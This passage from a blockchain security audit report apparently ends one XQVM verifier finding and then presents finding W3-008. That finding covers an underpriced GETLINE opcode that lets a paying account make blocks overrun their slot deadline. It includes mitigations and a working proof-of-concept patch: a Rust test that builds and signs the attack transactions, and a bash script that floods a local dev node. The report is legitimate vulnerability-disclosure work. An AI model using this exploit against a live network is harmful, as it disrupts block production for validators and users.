The VM checks every register access itself, so a wrongly approved program stops with a clean error. The same code ships unchanged in `xqvm` 0.5.0, which the compute mempool uses to verify transform programs when a job spec is registered ([xqvm.rs:75](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/xqvm.rs#L75), [mod.rs:732](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L732)).

#### Impact (Low)

The verifier approves programs it should reject, so a stored program can fail on every run with `VmUnsetRegister` or `VmRegisterType`, and some valid programs are wrongly rejected. No funds are at risk, because the VM checks every register access and stops with an error.

#### Mitigation

- Build the block ranges for both register checks from the leader set that `build_cfg` already computes, for example by returning it in `CfgContext` and sharing one helper. Alternatively, add every leader as a CFG node, so that unreachable blocks are skipped by the existing `top` check.
- Add regression tests for an unreachable block that ends in `HALT` after an unconditional jump, covering both the false accept and the false reject. Ship the fix in both `xqvm` 0.4.x (`pallet-xqvm`) and 0.5.x (compute mempool).

<a id="w3-008"></a>

### W3-008: Underpriced XQVM opcode `GETLINE` makes blocks overrun the slot deadline and drop slots

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `008-underpriced-xqvm-opcode-getline-makes-blocks-overrun-the-slo.md` |

Underpriced XQVM opcode `GETLINE` makes blocks overrun the slot deadline and drop slots

#### Summary

Every XQVM step is charged the same small amount of weight, but the `GETLINE` instruction does a lookup in a large program-built table that really costs 5 to 7 times that. The block weight limit is the only thing that keeps a block's execution inside the 4 second authoring window, and without this bug no amount of money gets past it. With `GETLINE`, an attacker fills that limit with work that really takes 5 to 7.5 seconds, so blocks miss their deadline and the chain loses about every other slot for as long as the attacker keeps paying.

#### Description

The runtime caps the work in one block by weight. A block may use 2 seconds of weight, and ordinary user transactions at most 1.5 seconds of it ([block weights](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L69-87)).

This cap is what keeps blocks inside BABE's timing. In a 6 second slot the author gets 4 seconds to build a block ([node config](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/node/src/service.rs#L320-321)). It stops adding transactions after about 3.5 seconds ([deadline](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/basic-authorship/src/basic_authorship.rs#L292)) and throws the block away at 4 seconds ([discard](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/consensus/slots/src/lib.rs#L206-L235)).

Without this bug, paying more cannot break that cap. An attacker can pay to fill every block, but a full block still runs in about 1.5 seconds and is produced on time.

`pallet-xqvm` prices execution as a flat `WeightPerStep * steps` ([execute](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L631-636)). `WeightPerStep` is twice the measured cost of one step of a `RANGE`/`NEXT` loop, about 35.9 ns ([runtime](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L521-526), [benchmark](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/benchmarking.rs#L328-347)).

A flat price is only sound if no step does much more work than another. That is why xqvm charges extra steps for opcodes whose work grows with data the program controls ([metering](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/metering.rs#L18-30)).

`GETLINE` breaks that rule. It reads one coefficient from a model's `BTreeMap` but pays only the 1 base step every instruction pays ([exec\_get\_line](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L2253-2267), [lookup](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/model.rs#L154-156)). The same crate charges 3 steps for this exact lookup when the grid opcodes do it ([GRID\_CELL\_STEPS](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/metering.rs#L58-67)).

```rust
// xqvm 0.4.0, src/vm.rs:2253-2267
fn exec_get_line(&mut self, pos: usize, reg: Register) -> Result<StepResult, Error> {
    let i = self.pop(pos)?;
    let grid = self.reg(reg).as_xqmx_grid() /* ... */;
    let usize_i = bounded_index(pos, i, grid.size())?;
    self.push_stack(grid.linear(usize_i), pos)?; // BTreeMap lookup, no extra steps charged
```

The program builds the table itself, up to about 419,000 entries inside the 16 MiB VM memory limit. If each entry holds the next index of a random permutation, every `GETLINE` feeds the next one. The program then does one scattered lookup per step and nothing else.

On a 16 vCPU AMD EPYC Genoa node running compiled Wasm, such a lookup took about 190 to 260 ns against the 35.9 ns it is charged.

| One block with the Normal class full | Honest heavy XQVM calls | `GETLINE` chain      |
| ------------------------------------ | ----------------------- | -------------------- |
| Weight charged                       | 1.5 s                   | 1.5 s                |
| Real execution                       | about 0.7 to 1.7 s      | about 5.1 to 7.5 s   |
| Fits the 4 s authoring window        | Yes                     | No, the slot is lost |
| Fee                                  | about 1.5 QUIP          | about 1.5 QUIP       |

So the bug is not a discount on spam. It lets the same fee buy a block that physically takes longer than the slot, which honest weight cannot do at any price.

The attacker fills each block with a small filler call and two chain calls of 19.5 million steps. The first chain ends before the 3.5 second cutoff, so the author also runs the second, and the block misses the 4 second deadline. The next slot gets an extended 8 second window and produces the block, so a single validator keeps only 1 block every 2 slots.

A failed execution keeps its full fee ([no refund on error](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L709)), so the program simply loops until its step limit. Discarded blocks cost the attacker nothing, because their fees are never applied.

On the repository's 3-validator `local3` network, the attacker used an ordinary non-validator account. Block production fell to 30 blocks in 81 slots, about 37 percent of normal. Validators still importing a 6 second block built on stale parents, so reorgs reached 6 blocks deep and the longest gap between blocks was 36 seconds.

#### Impact (Medium)

Any funded account can make the chain lose every other block slot on one validator, and about 63 percent of slots on a 3-validator network, for as long as it pays about 1.5 QUIP per produced block (roughly 450 QUIP per hour). The chain recovers as soon as the attacker stops.

#### Mitigation

- Charge `GETLINE` and `GETQUAD` extra steps for every read from a model. Size the charge from a maximum-size table with scattered keys, which needs on the order of 8 steps per read at today's price. Do not size it from the cache-hot 1,000-entry table the harness used for `GRID_CELL_STEPS`.
- Add `GETLINE`, `GETQUAD` and the grid scans over a maximum-size scattered table to [`examples/metering_calibration.rs`](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/examples/metering_calibration.rs#L146-180), then re-freeze the constants.
- Benchmark the worst one-step opcode (a `GETLINE` chain on a maximum-size table) next to `execute_step`. Derive `XqvmWeightPerStep` from the larger of the two, so one underpriced opcode can no longer break the block cap.

#### Proof of Concept

The patch below adds a helper test that hand-assembles the XQVM programs and signs the transactions, plus a script that runs them against a real `--dev` node in compiled Wasm, the node default. It was tested at commit [`28e2436e`](https://gitlab.com/quip.network/quip-validator/-/commit/28e2436e57f07057e56f25d62fb664d2714581d4), the latest `main`. The affected code is identical at the audit freeze `84d4075`, whose step price is about 12 percent higher, so the overrun there is about 4.5x.

Apply it from the repository root with `git apply poc.patch` and run `bash scripts/poc-xqvm-getline.sh`, which builds the release node if it is missing. It times one call of each program, then sends 10 blocks' worth of attack calls. On the EPYC machine it printed a chain call charged 0.75 s running 2.8 s (3.7 s in an earlier run) against 0.84 s for the benchmark loop, then 10 discarded proposals and 12 blocks in 22 slots.

```diff
diff --git a/runtime/tests/poc_xqvm_getline.rs b/runtime/tests/poc_xqvm_getline.rs
new file mode 100644
index 0000000..32ea68f
--- /dev/null
+++ b/runtime/tests/poc_xqvm_getline.rs
@@ -0,0 +1,249 @@
+//! PoC helper for `scripts/poc-xqvm-getline.sh` (ignored by default).
+//!
+//! Hand-assembles XQVM programs in the xqvm 0.4.0 XQBC format that
+//! `pallet-xqvm` links, and writes Alice-signed extrinsics for a running
+//! `--dev` chain. Env: POC_GENESIS (0x genesis hash), POC_OUT (dir),
+//! POC_PLAN (comma list), POC_NONCE0, POC_TIP.
+//!
+//! Plan items: `store:<prog>`, `exec:<prog>:<steps>`. Programs: `next`
+//! (the `execute_step` benchmark loop), `chain<N>` (N-entry model, then
+//! chained GETLINEs). Steps: a number, `pair` (largest limit two executes
+//! can share one block with), or `fill<S>` (fills the Normal class left
+//! over by two executes of S steps).
+
+use codec::Encode;
+use frame_support::{
+    dispatch::{DispatchClass, GetDispatchInfo},
+    BoundedVec,
+};
+use quip_protocol_runtime::{
+    configs, native_tx_extension, Address, Runtime, RuntimeCall, RuntimeGenesisConfig,
+    SignedPayload, System, UncheckedExtrinsic,
+};
+use quip_transaction_crypto::{account_id_from_public, HybridPair, HybridTxSignature};
+use sp_core::Pair as _;
+use sp_runtime::{
+    generic,
+    traits::{Hash as _, TransactionExtension as _},
+    BuildStorage,
+};
+use std::fmt::Write as _;
+
+// xqvm 0.4.0 opcodes (opcodes.yaml).
+const LIDX: u8 = 0x05;
+const NEXT: u8 = 0x07;
+const RANGE: u8 = 0x08;
+const LOAD: u8 = 0x0A;
+const POP: u8 = 0x10;
+const COPY: u8 = 0x1C;
+const MUL: u8 = 0x22;
+const MOD: u8 = 0x24;
+const BQMX: u8 = 0x40;
+const GETLINE: u8 = 0x60;
+const SETLINE: u8 = 0x61;
+const HALT: u8 = 0xFF;
+
+fn push(code: &mut Vec<u8>, v: i64) {
+    let w = (1usize..=8)
+        .find(|w| {
+            let half = 1i128 << (8 * w - 1);
+            (v as i128) >= -half && (v as i128) < half
+        })
+        .unwrap();
+    code.push(0x10 + w as u8); // PUSH1 = 0x11 .. PUSH8 = 0x18
+    code.extend_from_slice(&v.to_be_bytes()[8 - w..]);
+}
+
+fn crc32(data: &[u8]) -> u32 {
+    let mut crc = 0xFFFF_FFFFu32;
+    for &b in data {
+        crc ^= u32::from(b);
+        for _ in 0..8 {
+            crc = if crc & 1 != 0 { (crc >> 1) ^ 0xEDB8_8320 } else { crc >> 1 };
+        }
+    }
+    !crc
+}
+
+/// XQBC container: magic, version 1, slot counts, code length, CRC-32, code.
+fn container(code: &[u8]) -> Vec<u8> {
+    let mut out = b"XQBC".to_vec();
+    out.extend_from_slice(&[1, 0, 0]);
+    out.extend_from_slice(&(code.len() as u32).to_be_bytes());
+    out.extend_from_slice(&crc32(code).to_be_bytes());
+    out.extend_from_slice(code);
+    out
+}
+
+fn pow_mod(mut b: u64, mut e: u64, m: u64) -> u64 {
+    let mut r = 1u64;
+    b %= m;
+    while e > 0 {
+        if e & 1 == 1 {
+            r = r * b % m;
+        }
+        b = b * b % m;
+        e >>= 1;
+    }
+    r
+}
+
+/// A large primitive root of the prime `n`, so x -> a*x mod n walks all of
+/// 1..n-1 in one cycle with no locality between consecutive keys.
+fn primitive_root(n: u64) -> u64 {
+    assert!((2..).take_while(|d| d * d <= n).all(|d| n % d != 0), "n must be prime");
+    let mut factors = Vec::new();
+    let (mut m, mut d) = (n - 1, 2);
+    while d * d <= m {
+        if m % d == 0 {
+            factors.push(d);
+            while m % d == 0 {
+                m /= d;
+            }
+        }
+        d += 1;
+    }
+    if m > 1 {
+        factors.push(m);
+    }
+    (n / 3..n)
+        .find(|&g| factors.iter().all(|&q| pow_mod(g, (n - 1) / q, n) != 1))
+        .unwrap()
+}
+
+/// BQMX an n-variable model, set linear[i] = a*i mod n for every i (each
+/// SETLINE is charged 32 bytes and 13 extra steps), then run an unbounded
+/// loop of 8,000 chained GETLINEs. Each GETLINE pops x and pushes
+/// linear[x] = a*x mod n, the next key: one scattered BTreeMap lookup per
+/// charged step. It runs until the step limit stops it.
+fn chain_program(n: u64) -> Vec<u8> {
+    let a = primitive_root(n);
+    let mut c = Vec::new();
+    push(&mut c, n as i64);
+    c.extend_from_slice(&[BQMX, 0]);
+    push(&mut c, 0);
+    push(&mut c, n as i64);
+    c.push(RANGE);
+    c.extend_from_slice(&[LIDX, 1, LOAD, 1, COPY]);
+    push(&mut c, a as i64);
+    c.push(MUL);
+    push(&mut c, n as i64);
+    c.extend_from_slice(&[MOD, SETLINE, 0, NEXT]);
+    push(&mut c, 1);
+    push(&mut c, 0);
+    push(&mut c, 1i64 << 40);
+    c.push(RANGE);
+    for _ in 0..8_000 {
+        c.extend_from_slice(&[GETLINE, 0]);
+    }
+    c.extend_from_slice(&[NEXT, POP, HALT]);
+    container(&c)
+}
+
+/// The `execute_step` benchmark program shape, unbounded.
+fn next_program() -> Vec<u8> {
+    let mut c = Vec::new();
+    push(&mut c, 0);
+    push(&mut c, 1i64 << 40);
+    c.extend_from_slice(&[RANGE, NEXT, HALT]);
+    container(&c)
+}
+
+fn program(name: &str) -> Vec<u8> {
+    match name.strip_prefix("chain") {
+        Some(n) => chain_program(n.parse().unwrap()),
+        None if name == "next" => next_program(),
+        None => panic!("unknown program {name}"),
+    }
+}
+
+fn exec_call(prog: &str, steps: u64) -> RuntimeCall {
+    pallet_xqvm::Call::<Runtime>::execute {
+        program_hash: <Runtime as frame_system::Config>::Hashing::hash(&program(prog)),
+        calldata: BoundedVec::default(),
+        output_slots: 0,
+        step_limit: steps,
+    }
+    .into()
+}
+
+fn hex(b: &[u8]) -> String {
+    b.iter().fold(String::from("0x"), |mut s, x| {
+        write!(s, "{x:02x}").unwrap();
+        s
+    })
+}
+
+#[test]
+#[ignore]
+fn poc_xqvm_getline_generate() {
+    let env = |k: &str| std::env::var(k).unwrap_or_default();
+    let (out, plan) = (env("POC_OUT"), env("POC_PLAN"));
+    let nonce0: u32 = env("POC_NONCE0").parse().unwrap_or(0);
+    let tip: u128 = env("POC_TIP").parse().unwrap_or(0);
+    let g = env("POC_GENESIS");
+    let genesis = sp_core::H256::from_slice(
+        &(0..32).map(|i| u8::from_str_radix(&g[2 + 2 * i..4 + 2 * i], 16).unwrap()).collect::<Vec<_>>(),
+    );
+    std::fs::create_dir_all(&out).unwrap();
+
+    let mut ext =
+        sp_io::TestExternalities::new(RuntimeGenesisConfig::default().build_storage().unwrap());
+    ext.execute_with(|| {
+        System::set_block_number(1);
+        // CheckGenesis and CheckEra sign over the running chain's genesis hash.
+        frame_system::BlockHash::<Runtime>::insert(0u32, genesis);
+
+        let normal = <Runtime as frame_system::Config>::BlockWeights::get()
+            .get(DispatchClass::Normal)
+            .clone();
+        let normal_max = normal.max_total.unwrap().ref_time();
+        let wps = configs::XqvmWeightPerStep::get().ref_time();
+        let call_w = |s: u64| exec_call("next", s).get_dispatch_info().total_weight().ref_time();
+        let ext_w = native_tx_extension(generic::Era::Immortal, 0, 0)
+            .weight(&exec_call("next", 1))
+            .ref_time();
+        let per_tx = |s: u64| call_w(s) + ext_w + normal.base_extrinsic.ref_time();
+        let mut pair = configs::MaxStepLimit::get();
+        while 2 * per_tx(pair) > normal_max {
+            pair -= 1;
+        }
+        println!(
+            "RUNTIME weight_per_step_ps={wps} max_step_limit={} normal_class_cap_ps={normal_max} pair_steps={pair} pair_call_weight_ps={}",
+            configs::MaxStepLimit::get(),
+            call_w(pair)
+        );
+        let steps = |s: &str| -> u64 {
+            if let Some(c) = s.strip_prefix("fill") {
+                let c: u64 = c.parse().unwrap();
+                return (normal_max - 2 * per_tx(c) - per_tx(0)) / wps;
+            }
+            if s == "pair" { pair } else { s.parse().unwrap() }
+        };
+
+        let alice = HybridPair::from_string("//Alice", None).unwrap();
+        let who = account_id_from_public(&alice.public());
+        let mut lines = String::new();
+        for (i, spec) in plan.split(',').enumerate() {
+            let p: Vec<&str> = spec.split(':').collect();
+            let call: RuntimeCall = match p[0] {
+                "store" => pallet_xqvm::Call::<Runtime>::store_program {
+                    bytecode: program(p[1]).try_into().unwrap(),
+                }
+                .into(),
+                "exec" => exec_call(p[1], steps(p[2])),
+                other => panic!("bad plan item {other}"),
+            };
+            let w = call.get_dispatch_info().total_weight().ref_time();
+            let nonce = nonce0 + i as u32;
+            let tx_ext = native_tx_extension(generic::Era::Immortal, nonce, tip);
+            let payload = SignedPayload::new(call.clone(), tx_ext.clone()).unwrap();
+            let sig = payload.using_encoded(|e| HybridTxSignature::sign(&alice, e));
+            let xt: UncheckedExtrinsic =
+                generic::UncheckedExtrinsic::new_signed(call, Address::Id(who.clone()), sig, tx_ext)
+                    .into();
+            writeln!(lines, "{nonce} {spec} {w} {}", hex(&xt.encode())).unwrap();
+        }
+        std::fs::write(format!("{out}/txs.txt"), lines).unwrap();
+    });
+}
diff --git a/scripts/poc-xqvm-getline.sh b/scripts/poc-xqvm-getline.sh
new file mode 100755
index 0000000..9e34525
--- /dev/null
+++ b/scripts/poc-xqvm-getline.sh
@@ -0,0 +1,69 @@
+#!/usr/bin/env bash
+# PoC: one block's Normal weight cap (1.5 s) buys about 5x that in real execution
+# through XQVM GETLINE, so --dev block production loses every other slot.
+#
+# Usage: scripts/poc-xqvm-getline.sh   (from the repo root; needs curl)
+# Uses target/release/quip-network-node (built if missing; override with QUIP_NODE_BINARY).
+# The node must be built from this tree so the signed spec_version matches.
+set -euo pipefail
+cd "$(dirname "$0")/.."
+
+NODE="${QUIP_NODE_BINARY:-target/release/quip-network-node}"
+[[ -x "$NODE" ]] || cargo build --release -p quip-network-node
+NGROUPS="${POC_GROUPS:-10}"
+WORK="$(mktemp -d)"
+LOG="$WORK/node.log"
+RPC=http://127.0.0.1:9944
+
+"$NODE" --dev --base-path "$WORK/db" --rpc-port 9944 --no-prometheus --no-telemetry \
+  -lslots=debug,babe=debug >"$LOG" 2>&1 &
+NODE_PID=$!
+trap 'kill $NODE_PID 2>/dev/null || true; wait $NODE_PID 2>/dev/null || true' EXIT
+
+rpc() { curl -s -H 'content-type: application/json' -d "{\"id\":1,\"jsonrpc\":\"2.0\",\"method\":\"$1\",\"params\":$2}" "$RPC"; }
+best() { printf '%d' "$(rpc chain_getHeader '[]' | sed -E 's/.*"number":"(0x[0-9a-f]+)".*/\1/')"; }
+submit() { sed -n "$1p" "$WORK/txs.txt" | while read -r _ _ _ xt; do rpc author_submitExtrinsic "[\"$xt\"]" >/dev/null; done; }
+# Proposal time (ms) of the first block after log line $1 that carries a transaction.
+proposal_ms() {
+  for _ in $(seq 1 40); do
+    local l
+    l="$(tail -n +"$1" "$LOG" | grep -m1 -E 'Prepared block for proposing at [0-9]+ \([0-9]+ ms\).*extrinsics_count: [2-9]' || true)"
+    if [[ -n "$l" ]]; then sed -E 's/.*\(([0-9]+) ms\).*/\1/' <<<"$l"; return; fi
+    sleep 1
+  done
+  echo "?"
+}
+
+until rpc system_health '[]' | grep -q result; do sleep 1; done
+GENESIS="$(rpc chain_getBlockHash '[0]' | sed -E 's/.*"result":"(0x[0-9a-f]+)".*/\1/')"
+
+# Nonces 0-2 store, 3-5 calibrate (one execute per block), the rest attack.
+# Each attack group fills one block's Normal class: a small filler first, then
+# two GETLINE chains of 19.5M steps (tuned so the first finishes before the
+# proposer's 3.5 s inclusion deadline and the second runs past the 4 s slot window).
+ATTACK="$(for _ in $(seq 1 "$NGROUPS"); do printf ',exec:next:fill19500000,exec:chain300007:19500000,exec:chain300007:19500000'; done)"
+PLAN="store:next,store:chain1009,store:chain300007,exec:next:pair,exec:chain1009:pair,exec:chain300007:pair${ATTACK}"
+POC_OUT="$WORK" POC_GENESIS="$GENESIS" POC_TIP=1000000 POC_PLAN="$PLAN" \
+  cargo test -q -p quip-protocol-runtime --test poc_xqvm_getline -- --ignored --nocapture 2>&1 | grep '^RUNTIME'
+
+submit 1,3
+sleep 13
+
+echo "== Calibration: one execute per block, each charged ~749 ms of weight =="
+for n in 4 5 6; do
+  mark="$(wc -l <"$LOG")"
+  submit "$n,$n"
+  echo "$(sed -n "${n}p" "$WORK/txs.txt" | cut -d' ' -f2): $(proposal_ms "$mark") ms real"
+  sleep 8
+done
+
+echo "== Attack: $NGROUPS blocks' worth, each block charged the full 1,500 ms Normal cap =="
+mark="$(wc -l <"$LOG")"
+b0="$(best)"
+t0="$(date +%s)"
+submit "7,\$"
+sleep $((NGROUPS * 12 + 12))
+b1="$(best)"
+slots=$((($(date +%s) - t0) / 6))
+echo "slots elapsed: $slots, blocks produced: $((b1 - b0)), proposals discarded: $(tail -n +"$mark" "$LOG" | grep -c 'Discarding proposal')"
+tail -n +"$mark" "$LOG" | grep -E 'Prepared block for proposing|Discarding proposal' | sed -E 's/.*(Prepared block for proposing at [0-9]+ \([0-9]+ ms\)).*/\1/; s/.*(Discarding proposal.*)/\1/' | head -12
```
